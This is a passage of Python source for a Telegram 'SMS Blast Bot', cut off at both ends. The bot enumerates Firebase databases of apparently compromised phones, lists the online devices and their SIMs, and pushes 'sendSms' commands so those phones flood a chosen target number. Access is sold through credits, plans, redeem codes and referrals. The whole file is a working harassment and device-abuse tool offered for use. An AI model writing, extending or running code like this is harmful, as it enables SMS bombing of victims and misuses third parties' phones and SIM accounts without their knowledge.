    unique_fb_urls = list({fb["url"].rstrip("/").lower() for fb in fbs if isinstance(fb, dict) and fb.get("url")})
    url_to_devices = defaultdict(list)
    _dev_sem = asyncio.Semaphore(50)

    async def fetch_unique_url(clean_url: str):
        shallow_url = clean_url + "/clients.json?shallow=true"
        try:
            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=4)) as s:
                async with s.get(shallow_url) as r:
                    if r.status != 200:
                        return
                    txt = (await r.text()).strip()
                    if txt == "null" or not txt:
                        return
                    device_ids = json.loads(txt)
                    if not isinstance(device_ids, dict):
                        return

                    async def fetch_dev(dev_id: str):
                        try:
                            url = clean_url + f"/clients/{dev_id}.json"
                            async with _dev_sem:
                                async with s.get(url, timeout=aiohttp.ClientTimeout(total=3)) as r2:
                                    if r2.status == 200:
                                        txt2 = (await r2.text()).strip()
                                        if txt2 == "null" or not txt2:
                                            return None
                                        dev_data = json.loads(txt2)
                                        if isinstance(dev_data, dict) and device_is_online(dev_data):
                                            name = dev_data.get("deviceName") or dev_data.get("name") or dev_id[:16]
                                            raw_sims = dev_data.get("sims", [])
                                            sims = raw_sims if isinstance(raw_sims, list) else []
                                            return {
                                                "dev_id": dev_id,
                                                "dev_name": name,
                                                "sims": sims,
                                            }
                        except Exception:
                            pass
                        return None

                    dev_ids = list(device_ids.keys())
                    for i in range(0, len(dev_ids), 35):
                        batch = dev_ids[i : i + 35]
                        dev_tasks = [fetch_dev(dev_id) for dev_id in batch]
                        dev_results = await asyncio.gather(*dev_tasks)
                        for res in dev_results:
                            if res:
                                url_to_devices[clean_url].append(res)
        except Exception:
            pass

    await asyncio.gather(*(fetch_unique_url(u) for u in unique_fb_urls))

    # Multiply devices across every single duplicate database in the list
    results = []
    for fb in fbs:
        if isinstance(fb, dict) and fb.get("url"):
            clean_u = fb["url"].rstrip("/").lower()
            devices_found = url_to_devices.get(clean_u, [])
            for dv in devices_found:
                results.append({
                    "fb_id": fb.get("id"),
                    "fb_url": fb["url"],
                    "fb_label": fb.get("label", fb["url"][:30]),
                    "dev_id": dv["dev_id"],
                    "dev_name": dv["dev_name"],
                    "sims": dv["sims"],
                })

    return results


async def send_sms_via_device(
    fb_url: str, dev_id: str, sim_slot: int, to: str, message: str
) -> bool:
    return await fb_put(
        fb_url,
        f"/clients/{dev_id}/webhookEvent/sendSms.json",
        {
            "from": sim_slot,
            "to": to.strip(),
            "message": message.strip(),
            "isSended": False,
            "timestamp": int(time.time()),
        },
    )


async def check_membership(bot: Bot, uid: int, channel_id: str) -> bool:
    try:
        chat_id = (
            int(str(channel_id).strip())
            if str(channel_id).startswith("-100")
            or str(channel_id).isdigit()
            or str(channel_id).startswith("-")
            else str(channel_id)
        )
        member = await bot.get_chat_member(chat_id, uid)
        return member.status in ("member", "administrator", "creator")
    except Exception as e:
        log.error(f"Force Join check failed for channel {channel_id}: {e}")
        return False


async def user_joined_all(bot: Bot, uid: int, d: dict) -> tuple[bool, list]:
    if is_owner(uid, d):
        return True, []

    fj = d.get("force_join", {})
    if not fj.get("enabled", False):
        return True, []

    channels = fj.get("channels", [])
    missing = []
    for ch in channels:
        if isinstance(ch, dict) and ch.get("required", True):
            if not await check_membership(bot, uid, ch["id"]):
                missing.append(ch)
    return len(missing) == 0, missing


def force_join_text(missing: list) -> str:
    lines = [
        f"{em(EMOJI_CROSS, '⛔')} <b>{sc('bot use karne ke liye pehle join karein!')}</b>\n\n",
        f"{em(EMOJI_BELL, '👇')} ɴɪᴄʜᴇ ᴅɪʏᴇ ɢᴀʏᴇ ᴄʜᴀɴɴᴇʟs/ɢʀᴏᴜᴘs ᴊᴏɪɴ ᴋᴀʀᴇɪɴ:",
    ]
    for ch in missing:
        raw_link = str(ch.get("link", "")).strip()
        if not raw_link.startswith("http://") and not raw_link.startswith("https://"):
            link = (
                f"https://t.me/{raw_link.lstrip('@')}"
                if not raw_link.startswith("-100")
                else "https://t.me/rebel_vps_feedback"
            )
        else:
            link = raw_link
        title = html.escape(str(ch.get("title", "Channel")))
        lines.append(f"\n• <a href='{link}'>{title}</a>")
    lines.append(f"\n\n<i>{sc('join karne ke baad start button dabayein.')}</i>")
    return "\n".join(lines)


def fmt_time(ts: int) -> str:
    return datetime.fromtimestamp(ts).strftime("%d/%m/%Y %H:%M")


def fmt_duration(seconds: int) -> str:
    if seconds < 60:
        return f"{seconds}s"
    return f"{seconds // 60}m {seconds % 60}s"


def owner_panel_text(d: dict) -> str:
    fbs = d.get("firebases", [])
    owners = d.get("owners", [])
    admins = d.get("admins", [])
    users = d.get("users", {})
    stats = d.get("stats", {})
    videos = d.get("videos", [])
    mode = (
        f"{em(EMOJI_CHECK, '🟢')} ғʀᴇᴇ"
        if d.get("free_mode")
        else f"{em(EMOJI_CROSS, '🔴')} ᴀᴘᴘʀᴏᴠᴀʟ ʀᴇǫᴜɪʀᴇᴅ"
    )
    fj = d.get("force_join", {})
    fj_status = (
        f"{em(EMOJI_CHECK, '🟢')} ᴏɴ" if fj.get("enabled") else f"{em(EMOJI_CROSS, '🔴')} ᴏғғ"
    )
    active_sessions = len([s for s in USER_SESSIONS.values() if s.task and not s.task.done()])
    scan_info = get_scan_status()

    fb_lines = []
    fb_items = list(FB_DEVICE_COUNTS.items())
    shown_count = 0
    max_display = 5
    for fb_id, fb_data in fb_items:
        if shown_count >= max_display:
            remaining = len(fb_items) - max_display
            fb_lines.append(f"  {em(EMOJI_STAR, '➕')} +{remaining} more firebase(s)...")
            break
        age = int(time.time() - fb_data.get("last_update", 0))
        status = (
            em(EMOJI_CHECK, "🟢")
            if age < 60
            else em(EMOJI_WARNING, "🟡")
            if age < 300
            else em(EMOJI_CROSS, "🔴")
        )
        safe_fb_label = html.escape(str(fb_data["label"])[:20])
        fb_lines.append(f"  {status} {safe_fb_label}: {fb_data['online']} ᴏɴʟɪɴᴇ")
        shown_count += 1
    fb_summary = "\n".join(fb_lines) if fb_lines else f"  {em(EMOJI_WARNING, '😴')} ɴᴏ ᴅᴀᴛᴀ"

    protected_count = len(PROTECTED_NUMBERS)

    return (
        f"{em(EMOJI_CROWN, '👑')} <b>{sc('owner panel')}</b> — sᴍs ʙʟᴀsᴛ ʙᴏᴛ {_VERSION}\n"
        f"<b>Owner:</b> {SUPER_ADMIN_NAME}\n\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"{em(EMOJI_FIRE, '🔥')} ғɪʀᴇʙᴀsᴇ ᴅʙs  : <b>{len(fbs)}</b>\n"
        f"{em(EMOJI_CROWN, '👑')} sᴜᴘᴇʀ ᴀᴅᴍɪɴs  : <b>{len(owners)}</b>/6\n"
        f"{em(EMOJI_SHIELD, '🛡')} ᴀᴅᴍɪɴs        : <b>{len(admins)}</b>\n"
        f"{em(EMOJI_STAR, '👥')} ᴛᴏᴛᴀʟ ᴜsᴇʀs   : <b>{len(users)}</b>\n"
        f"{em(EMOJI_VIDEO, '📹')} ᴠɪᴅᴇᴏs        : <b>{len(videos)}</b>\n"
        f"{em(EMOJI_CHECK, '📤')} ᴛᴏᴛᴀʟ sᴇɴᴛ    : <b>{stats.get('total_sent', 0)}</b>\n"
        f"{em(EMOJI_CROSS, '❌')} ᴛᴏᴛᴀʟ ғᴀɪʟᴇᴅ  : <b>{stats.get('total_failed', 0)}</b>\n"
        f"{em(EMOJI_ROCKET, '🚀')} ᴀᴄᴛɪᴠᴇ sᴇɴᴅs  : <b>{active_sessions}</b>\n"
        f"{em(EMOJI_GIFT, '🔓')} ᴀᴄᴄᴇss ᴍᴏᴅᴇ   : {mode}\n"
        f"{em(EMOJI_BELL, '📢')} ғᴏʀᴄᴇ ᴊᴏɪɴ    : {fj_status}\n"
        f"{em(EMOJI_MONEY, '💳')} ᴘʀɪᴄɪɴɢ ᴘʟᴀɴs : <b>{len(d.get('pricing', {}).get('plans', []))}</b>\n"
        f"{em(EMOJI_LOCK, '🔒')} ᴘʀᴏᴛᴇᴄᴛᴇᴅ     : <b>{protected_count}</b>\n"
        f"{em(EMOJI_PHONE, '📱')} ᴘᴇʀ ғɪʀᴇʙᴀsᴇ  :\n{fb_summary}\n"
        f"{em(EMOJI_GEAR, '🔄')} sᴄᴀɴɴᴇʀ       : {scan_info}\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"<i>👇 Niche diye gaye clean category buttons se manage karein.</i>"
    )


def admin_panel_text(d: dict) -> str:
    users = d.get("users", {})
    stats = d.get("stats", {})
    banned = d.get("banned", [])
    videos = d.get("videos", [])
    mode = (
        f"{em(EMOJI_CHECK, '🟢')} ғʀᴇᴇ"
        if d.get("free_mode")
        else f"{em(EMOJI_CROSS, '🔴')} ᴀᴘᴘʀᴏᴠᴀʟ ʀᴇǫᴜɪʀᴇᴅ"
    )
    active_sessions = len([s for s in USER_SESSIONS.values() if s.task and not s.task.done()])
    scan_info = get_scan_status()

    fb_lines = []
    fb_items = list(FB_DEVICE_COUNTS.items())
    shown_count = 0
    max_display = 5
    for fb_id, fb_data in fb_items:
        if shown_count >= max_display:
            remaining = len(fb_items) - max_display
            fb_lines.append(f"  {em(EMOJI_STAR, '➕')} +{remaining} more firebase(s)...")
            break
        age = int(time.time() - fb_data.get("last_update", 0))
        status = (
            em(EMOJI_CHECK, "🟢")
            if age < 60
            else em(EMOJI_WARNING, "🟡")
            if age < 300
            else em(EMOJI_CROSS, "🔴")
        )
        safe_fb_label = html.escape(str(fb_data["label"])[:20])
        fb_lines.append(f"  {status} {safe_fb_label}: {fb_data['online']} ᴏɴʟɪɴᴇ")
        shown_count += 1
    fb_summary = "\n".join(fb_lines) if fb_lines else f"  {em(EMOJI_WARNING, '😴')} ɴᴏ ᴅᴀᴛᴀ"

    protected_count = len(PROTECTED_NUMBERS)

    return (
        f"{em(EMOJI_SHIELD, '🛡')} <b>{sc('admin panel')}</b> — sᴍs ʙʟᴀsᴛ ʙᴏᴛ {_VERSION}\n\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"{em(EMOJI_STAR, '👥')} ᴛᴏᴛᴀʟ ᴜsᴇʀs   : <b>{len(users)}</b>\n"
        f"{em(EMOJI_VIDEO, '📹')} ᴠɪᴅᴇᴏs        : <b>{len(videos)}</b>\n"
        f"{em(EMOJI_CROSS, '🚫')} ʙᴀɴɴᴇᴅ        : <b>{len(banned)}</b>\n"
        f"{em(EMOJI_CHECK, '📤')} ᴛᴏᴛᴀʟ sᴇɴᴛ    : <b>{stats.get('total_sent', 0)}</b>\n"
        f"{em(EMOJI_CROSS, '❌')} ᴛᴏᴛᴀʟ ғᴀɪʟᴇᴅ  : <b>{stats.get('total_failed', 0)}</b>\n"
        f"{em(EMOJI_ROCKET, '🚀')} ᴀᴄᴛɪᴠᴇ sᴇɴᴅs  : <b>{active_sessions}</b>\n"
        f"{em(EMOJI_FIRE, '🔥')} ғɪʀᴇʙᴀsᴇ ᴅʙs  : <b>{len(d.get('firebases', []))}</b>\n"
        f"{em(EMOJI_LOCK, '🔒')} ᴘʀᴏᴛᴇᴄᴛᴇᴅ     : <b>{protected_count}</b>\n"
        f"{em(EMOJI_PHONE, '📱')} ᴘᴇʀ ғɪʀᴇʙᴀsᴇ  :\n{fb_summary}\n"
        f"{em(EMOJI_GIFT, '🔓')} ᴀᴄᴄᴇss ᴍᴏᴅᴇ   : {mode}\n"
        f"{em(EMOJI_GEAR, '🔄')} sᴄᴀɴɴᴇʀ       : {scan_info}\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"<i>👇 Niche buttons se admin panel control karein.</i>"
    )


def user_home_text(uid: int, d: dict) -> str:
    udata = d["users"].get(str(uid), {})
    fbs = d.get("firebases", [])
    credits = udata.get("credits", 0)
    scan_info = get_scan_status()
    return (
        f"{em(EMOJI_PHONE, '📱')} <b>sᴍs ʙʟᴀsᴛ ʙᴏᴛ {_VERSION}</b>\n"
        f"<b>Owner:</b> {SUPER_ADMIN_NAME}\n\n"
        f"{em(EMOJI_STAR, '👤')} ʀᴏʟᴇ    : {role_tag(uid, d)}\n"
        f"{em(EMOJI_MONEY, '💰')} ᴄʀᴇᴅɪᴛs : <b>{credits}</b>\n"
        f"{em(EMOJI_STAR, '🔢')} ᴜsᴇs    : <b>{udata.get('uses', 0)}</b>\n"
        f"{em(EMOJI_FIRE, '🔥')} ᴀᴘɪs    : <b>{len(fbs)}</b> ғɪʀᴇʙᴀsᴇ(s)\n"
        f"{em(EMOJI_GEAR, '🔄')} sᴄᴀɴɴᴇʀ : {scan_info}\n\n"
        f"ᴛᴀᴘ <b>{sc('🚀 start blast')}</b> ʙᴇʟᴏᴡ ᴛᴏ sᴛᴀʀᴛ {em(EMOJI_ROCKET, '🚀')}"
    )


def api_stats_text(d: dict) -> str:
    stats = d.get("stats", {})
    api_use = stats.get("api_usage", {})
    fbs = {fb["id"]: fb for fb in d.get("firebases", []) if isinstance(fb, dict) and "id" in fb}

    lines = [
        f"{em(EMOJI_STAR, '📊')} <b>{sc('api stats')}</b>\n",
        f"{em(EMOJI_CHECK, '📤')} ᴛᴏᴛᴀʟ sᴇɴᴛ   : <b>{stats.get('total_sent', 0)}</b>",
        f"{em(EMOJI_CROSS, '❌')} ᴛᴏᴛᴀʟ ғᴀɪʟᴇᴅ : <b>{stats.get('total_failed', 0)}</b>\n",
        "━━━━━━━━━━━━━━━━━━",
        f"<b>{sc('per firebase:')}</b>",
    ]
    if not api_use:
        lines.append(f"  {em(EMOJI_WARNING, '😴')} ɴᴏ ᴜsᴀɢᴇ ʏᴇᴛ.")
    for fb_id, fb_stats in api_use.items():
        fb = fbs.get(fb_id)
        label = fb.get("label", fb_id[:20]) if fb else fb_id[:20]
        label = html.escape(str(label))
        sent = fb_stats.get("sent", 0)
        failed = fb_stats.get("failed", 0)
        lines.append(
            f"{em(EMOJI_FIRE, '🔥')} {label}\n   {em(EMOJI_CHECK, '✅')} {sent} sᴇɴᴛ  {em(EMOJI_CROSS, '❌')} {failed} ғᴀɪʟᴇᴅ"
        )
    return "\n".join(lines)


def get_main_kb(uid: int, d: dict) -> ReplyKeyboardMarkup:
    if is_owner(uid, d):
        return owner_main_keyboard()
    elif is_admin(uid, d):
        return admin_main_keyboard()
    return user_main_keyboard()


R = Router()


# ========== COMMAND HANDLERS ==========
@R.message(CommandStart(deep_link=True))
async def cmd_start_deep(msg: Message, state: FSMContext):
    await state.clear()
    uid = msg.from_user.id
    asyncio.create_task(send_fire_effect_private(msg.bot, msg.chat.id))

    name = msg.from_user.full_name or "User"
    username = f"@{msg.from_user.username}" if msg.from_user.username else "No Username"
    d = load()
    is_new = reg_user(uid, name, d)

    if is_new:
        log_text = (
            f"🆕 <b>NEW USER JOINED</b>\n\n"
            f"👤 <b>Name:</b> {html.escape(name)}\n"
            f"🆔 <b>User ID:</b> <code>{uid}</code>\n"
            f"🌐 <b>Username:</b> {username}\n"
            f"📅 <b>Time:</b> <code>{fmt_time(int(time.time()))}</code>"
        )
        asyncio.create_task(send_channel_log(msg.bot, log_text))

    args = msg.text.split()
    code = args[1] if len(args) > 1 else ""

    if code.startswith("REF"):
        if not d["users"].get(str(uid), {}).get("referred_by"):
            success, msg_text, referrer = process_referral(uid, code, d)
            if success and referrer:
                try:
                    ref_name = html.escape(d["users"].get(str(uid), {}).get("name", "Someone"))
                    await msg.bot.send_message(
                        referrer,
                        f"{em(EMOJI_GIFT, '🎉')} <b>{ref_name}</b> ne aapka referral code use kiya!\n"
                        f"{em(EMOJI_MONEY, '💰')} Aapko +{d['settings']['ref_credits']} credits mile hain.\n"
                        f"{em(EMOJI_MONEY, '💰')} Unko bhi +{d['settings']['ref_credits']} credits mile hain.",
                        parse_mode="HTML",
                    )
                except Exception:
                    pass

    save(d)

    joined, missing = await user_joined_all(msg.bot, uid, d)
    if not joined:
        await msg.answer(
            force_join_text(missing),
            reply_markup=get_main_kb(uid, d),
            parse_mode="HTML",
            disable_web_page_preview=True,
        )
        return

    asyncio.create_task(
        send_random_video(
            msg.bot,
            msg.chat.id,
            caption=f"{em(EMOJI_ROCKET, '🚀')} Welcome to SMS Blast Bot!\nOwner: {SUPER_ADMIN_NAME}\nManager: @Titanium_Ansh",
        )
    )

    if is_owner(uid, d):
        await msg.answer(owner_panel_text(d), reply_markup=owner_main_keyboard(), parse_mode="HTML")
        return
    if is_admin(uid, d):
        await msg.answer(admin_panel_text(d), reply_markup=admin_main_keyboard(), parse_mode="HTML")
        return
    if is_banned(uid, d):
        await msg.answer(
            f"{em(EMOJI_CROSS, '🚫')} <b>Aapko ban kar diya gaya hai.</b>\nAdmin se contact karein.",
            parse_mode="HTML",
        )
        return
    if not can_use(uid, d):
        await msg.answer(
            f"{em(EMOJI_CROSS, '⛔')} <b>Access nahi hai!</b>\n\nOwner se approval lein.",
            parse_mode="HTML",
        )
        return

    await msg.answer(user_home_text(uid, d), reply_markup=user_main_keyboard(), parse_mode="HTML")


@R.message(Command("start"))
async def cmd_start(msg: Message, state: FSMContext):
    await state.clear()
    uid = msg.from_user.id
    asyncio.create_task(send_fire_effect_private(msg.bot, msg.chat.id))

    name = msg.from_user.full_name or "User"
    username = f"@{msg.from_user.username}" if msg.from_user.username else "No Username"
    d = load()
    is_new = reg_user(uid, name, d)
    save(d)

    if is_new:
        log_text = (
            f"🆕 <b>NEW USER JOINED</b>\n\n"
            f"👤 <b>Name:</b> {html.escape(name)}\n"
            f"🆔 <b>User ID:</b> <code>{uid}</code>\n"
            f"🌐 <b>Username:</b> {username}\n"
            f"📅 <b>Time:</b> <code>{fmt_time(int(time.time()))}</code>"
        )
        asyncio.create_task(send_channel_log(msg.bot, log_text))

    joined, missing = await user_joined_all(msg.bot, uid, d)
    if not joined:
        await msg.answer(
            force_join_text(missing),
            reply_markup=get_main_kb(uid, d),
            parse_mode="HTML",
            disable_web_page_preview=True,
        )
        return

    asyncio.create_task(
        send_random_video(
            msg.bot,
            msg.chat.id,
            caption=f"{em(EMOJI_ROCKET, '🚀')} Welcome to SMS Blast Bot!\nOwner: {SUPER_ADMIN_NAME}",
        )
    )

    if is_owner(uid, d):
        await msg.answer(owner_panel_text(d), reply_markup=owner_main_keyboard(), parse_mode="HTML")
        return
    if is_admin(uid, d):
        await msg.answer(admin_panel_text(d), reply_markup=admin_main_keyboard(), parse_mode="HTML")
        return
    if is_banned(uid, d):
        await msg.answer(
            f"{em(EMOJI_CROSS, '🚫')} <b>Aapko ban kar diya gaya hai.</b>\nAdmin se contact karein.",
            parse_mode="HTML",
        )
        return
    if not can_use(uid, d):
        await msg.answer(
            f"{em(EMOJI_CROSS, '⛔')} <b>Access nahi hai!</b>\n\nOwner se approval lein.",
            parse_mode="HTML",
        )
        return

    await msg.answer(user_home_text(uid, d), reply_markup=user_main_keyboard(), parse_mode="HTML")


# ========== LOGS EXPORT FUNCTION ==========
@R.message(Command("logs"))
async def cmd_logs(msg: Message, state: FSMContext):
    await state.clear()
    uid = msg.from_user.id
    d = load()
    if not is_owner(uid, d):
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Owner only!", parse_mode="HTML")
        return

    log_lines = []
    log_lines.append("=" * 60)
    log_lines.append("  SMS BLAST BOT - FULL DATABASE LOG EXPORT")
    log_lines.append(f"  Exported by: {uid} | Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    log_lines.append("=" * 60)
    log_lines.append("")

    log_lines.append("[BOT INFO]")
    log_lines.append(f"Version: {_VERSION}")
    log_lines.append(f"Main Owner: {MAIN_OWNER}")
    log_lines.append(f"Super Admin: {SUPER_ADMIN_NAME}")
    log_lines.append(f"Log Channel: {LOG_CHANNEL_ID}")
    log_lines.append("")

    log_lines.append("[OWNERS & ADMINS]")
    log_lines.append(f"Owners ({len(d.get('owners', []))}): {d.get('owners', [])}")
    log_lines.append(f"Admins ({len(d.get('admins', []))}): {d.get('admins', [])}")
    log_lines.append(f"Banned ({len(d.get('banned', []))}): {d.get('banned', [])}")
    log_lines.append("")

    log_lines.append("[SETTINGS]")
    settings = d.get("settings", {})
    log_lines.append(f"Free Mode: {d.get('free_mode', False)}")
    log_lines.append(f"Ref Credits: {settings.get('ref_credits', 3)}")
    log_lines.append(f"Max Owners: {settings.get('max_owners', 6)}")
    log_lines.append("")

    fj = d.get("force_join", {})
    log_lines.append(f"[FORCE JOIN] Enabled: {fj.get('enabled', False)}")
    for ch in fj.get("channels", []):
        if isinstance(ch, dict):
            log_lines.append(
                f"  - {ch.get('title', 'Channel')} | ID: {ch.get('id')} | Link: {ch.get('link')} | Required: {ch.get('required', True)}"
            )
    log_lines.append("")

    fbs = d.get("firebases", [])
    log_lines.append(f"[FIREBASE DATABASES] Total: {len(fbs)}")
    for fb in fbs:
        if isinstance(fb, dict):
            fb_count = FB_DEVICE_COUNTS.get(fb.get("id"), {})
            log_lines.append(f"  - ID: {fb.get('id')}")
            log_lines.append(f"    Label: {fb.get('label', 'N/A')}")
            log_lines.append(f"    URL: {fb.get('url')}")
            log_lines.append(f"    Added: {fmt_time(fb.get('added_at', 0))}")
            log_lines.append(f"    Online Devices: {fb_count.get('online', 0)}")
    log_lines.append("")

    users = d.get("users", {})
    log_lines.append(f"[USERS] Total: {len(users)}")
    for uid_str, udata in users.items():
        if isinstance(udata, dict):
            log_lines.append(f"  User ID: {uid_str}")
            log_lines.append(f"    Name: {udata.get('name', 'Unknown')}")
            log_lines.append(f"    Credits: {udata.get('credits', 0)}")
            log_lines.append(f"    Manual Added: {udata.get('manual_added_credits', 0)}")
            log_lines.append(f"    Uses: {udata.get('uses', 0)}")
            log_lines.append(f"    Joined: {fmt_time(udata.get('joined_at', 0))}")
            log_lines.append(f"    Refer Code: {udata.get('refer_code', 'None')}")
            log_lines.append(f"    Referred By: {udata.get('referred_by', 'None')}")
    log_lines.append("")

    stats = d.get("stats", {})
    log_lines.append("[STATS]")
    log_lines.append(f"Total Sent: {stats.get('total_sent', 0)}")
    log_lines.append(f"Total Failed: {stats.get('total_failed', 0)}")
    api_usage = stats.get("api_usage", {})
    if api_usage:
        log_lines.append("Per Firebase Usage:")
        for fb_id, fb_stats in api_usage.items():
            if isinstance(fb_stats, dict):
                log_lines.append(
                    f"  - {fb_id}: Sent={fb_stats.get('sent', 0)}, Failed={fb_stats.get('failed', 0)}"
                )
    log_lines.append("")

    protected = d.get("protected_numbers", {})
    log_lines.append(f"[PROTECTED NUMBERS] Total: {len(protected)}")
    for num, protector in protected.items():
        log_lines.append(f"  - {num} | Protected By: {protector}")
    log_lines.append("")

    plans = d.get("pricing", {}).get("plans", [])
    log_lines.append(f"[PRICING PLANS] Total: {len(plans)}")
    for plan in plans:
        if isinstance(plan, dict):
            log_lines.append(
                f"  - {plan.get('name', 'Plan')}: {plan.get('price', 0)} {plan.get('currency', 'INR')} = {plan.get('credits', 0)} credits"
            )
    log_lines.append("")

    codes = d.get("redeem_codes", {})
    log_lines.append(f"[REDEEM CODES] Total: {len(codes)}")
    for code, cdata in codes.items():
        if isinstance(cdata, dict):
            log_lines.append(
                f"  - {code}: {cdata.get('credits', 0)} credits | Uses Left: {cdata.get('uses_left', 0)} | Used By: {len(cdata.get('used_by', []))}"
            )
    log_lines.append("")

    videos = d.get("videos", [])
    log_lines.append(f"[VIDEOS] Total: {len(videos)}")
    for i, vid in enumerate(videos, 1):
        log_lines.append(f"  #{i}: {str(vid)[:50]}...")
    log_lines.append("")

    activity = d.get("activity_log", [])
    log_lines.append(f"[ACTIVITY LOG] Total: {len(activity)} (Last 50)")
    for entry in activity[-50:]:
        if isinstance(entry, dict):
            ts = fmt_time(entry.get("timestamp", 0))
            log_lines.append(
                f"  [{ts}] UID:{entry.get('uid', 0)} | Action:{entry.get('action', 'unknown')} | {entry.get('details', '')}"
            )
    log_lines.append("")

    log_lines.append("=" * 60)
    log_lines.append("  END OF LOG EXPORT")
    log_lines.append("=" * 60)

    log_text = "\n".join(log_lines)
    file_bytes = io.BytesIO(log_text.encode("utf-8"))
    file_bytes.name = f"blast_bot_logs_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"

    await msg.answer_document(
        document=BufferedInputFile(file_bytes.getvalue(), filename=file_bytes.name),
        caption=f"{em(EMOJI_GEAR, '📜')} <b>Full Database Log Export</b>",
        reply_markup=get_main_kb(uid, d),
        parse_mode="HTML",
    )


# ========== CANCEL & BACK BUTTON HANDLERS ==========
@R.message(
    F.text.in_(
        {
            "❌ Cancel",
            "❌ ᴄᴀɴᴄᴇʟ",
            "🔙 Back to Owner Panel",
            "🔙 ʙᴀᴄᴋ ᴛᴏ ᴏᴡɴᴇʀ ᴘᴀɴᴇʟ",
            "🔙 Back to Menu",
        }
    )
)
async def btn_back_or_cancel(msg: Message, state: FSMContext):
    await state.clear()
    d = load()
    uid = msg.from_user.id
    if is_owner(uid, d):
        await msg.answer(owner_panel_text(d), reply_markup=owner_main_keyboard(), parse_mode="HTML")
    elif is_admin(uid, d):
        await msg.answer(admin_panel_text(d), reply_markup=admin_main_keyboard(), parse_mode="HTML")
    else:
        await msg.answer(user_home_text(uid, d), reply_markup=user_main_keyboard(), parse_mode="HTML")


# ========== START BLAST FLOW ==========
@R.message(F.text.in_({"🚀 Start Blast", "🚀 sᴛᴀʀᴛ ʙʟᴀsᴛ"}))
async def btn_start_blast(msg: Message, state: FSMContext):
    d = load()
    uid = msg.from_user.id
    joined, missing = await user_joined_all(msg.bot, uid, d)
    if not joined:
        await msg.answer(
            force_join_text(missing),
            reply_markup=get_main_kb(uid, d),
            parse_mode="HTML",
            disable_web_page_preview=True,
        )
        return
    if not can_use(uid, d):
        await msg.answer(
            f"{em(EMOJI_CROSS, '⛔')} Access nahi hai!",
            reply_markup=get_main_kb(uid, d),
            parse_mode="HTML",
        )
        return
    await state.set_state(S.send_number)
    await msg.answer(
        f"{em(EMOJI_PHONE, '📞')} <b>{sc('step 1/4')} — {sc('number')}</b>\n\n"
        f"Jis number pe SMS bhejna hai woh enter karo:\n"
        f"<i>Aap 10-digit number (e.g. <code>9876543210</code>) ya <code>+919876543210</code> bhej sakte hain.</i>",
        reply_markup=cancel_keyboard(),
        parse_mode="HTML",
    )


@R.message(S.send_number)
async def state_got_number(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel", "🔙 Back to Menu"]:
        await btn_back_or_cancel(msg, state)
        return
    number = normalize_number(msg.text)
    if not number:
        await msg.answer(
            f"{em(EMOJI_CROSS, '❌')} Invalid number format! Sahi 10-digit ya country code wala number bhejo (e.g. <code>9876543210</code> ya <code>+919876543210</code>):",
            parse_mode="HTML",
        )
        return

    if number in PROTECTED_NUMBERS:
        protector_uid = PROTECTED_NUMBERS[number]
        if not is_owner(msg.from_user.id, load()) and msg.from_user.id != protector_uid:
            await msg.answer(
                f"{em(EMOJI_LOCK, '🔒')} <b>Ye number protected hai!</b>\n\n"
                f"Sirf Owner/Super Admin is number pe SMS bhej sakte hain.",
                reply_markup=get_main_kb(msg.from_user.id, load()),
                parse_mode="HTML",
            )
            await state.clear()
            return

    await state.update_data(number=number)
    await state.set_state(S.send_message)
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} Target Number: <code>{mask_number(number)}</code>\n\n"
        f"{em(EMOJI_STAR, '💬')} <b>{sc('step 2/4')} — {sc('message')}</b>\n\n"
        f"Jo SMS message bhejna hai woh type karke send karein:",
        reply_markup=cancel_keyboard(),
        parse_mode="HTML",
    )


@R.message(S.send_message)
async def state_got_message(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel", "🔙 Back to Menu"]:
        await btn_back_or_cancel(msg, state)
        return
    await state.update_data(message=msg.text.strip())
    await state.set_state(S.send_speed)
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} Message Saved!\n\n"
        f"{em(EMOJI_ROCKET, '⚡')} <b>{sc('step 3/4')} — {sc('speed')}</b>\n\n"
        f"Niche button se sending speed select karein:",
        reply_markup=speed_keyboard(),
        parse_mode="HTML",
    )


@R.message(S.send_speed)
async def state_got_speed(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel"]:
        await btn_back_or_cancel(msg, state)
        return
    txt = msg.text.lower()
    if "fast" in txt:
        selected_speed = SPEED_FAST
        speed_label = "🚀 FAST"
    elif "slow" in txt:
        selected_speed = SPEED_SLOW
        speed_label = "🐢 SLOW"
    else:
        selected_speed = SPEED_MEDIUM
        speed_label = "⚡ MEDIUM"

    await state.update_data(send_speed=selected_speed)
    await state.set_state(S.send_count)

    d = load()
    uid = msg.from_user.id
    devices = get_cached_devices()
    if not devices:
        devices = await get_all_online_devices(d)
    count = len(devices)

    credit_info = ""
    if not is_admin(uid, d) and not is_owner(uid, d):
        user_credits = get_user_credits(uid, d)
        credit_info = f"\n{em(EMOJI_MONEY, '💰')} Your Credits: <b>{user_credits}</b> (max {user_credits} bhej sakte hain)\n"

    await msg.answer(
        f"{speed_label} <b>Selected!</b>\n\n"
        f"{em(EMOJI_STAR, '📊')} <b>{sc('step 4/4')} — {sc('count')}</b>\n\n"
        f"{em(EMOJI_FIRE, '🔥')} Online APIs : <b>{count}</b>\n"
        f"{em(EMOJI_CHECK, '📤')} Device Capacity: <b>{count * 3}</b> SMS{credit_info}\n\n"
        f"Kitne SMS bhejna hai? (Number type karein, e.g. 50):",
        reply_markup=cancel_keyboard(),
        parse_mode="HTML",
    )


@R.message(S.send_count)
async def state_got_count(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel", "🔙 Back to Menu"]:
        await btn_back_or_cancel(msg, state)
        return
    d = load()
    uid = msg.from_user.id
    fsmd = await state.get_data()
    try:
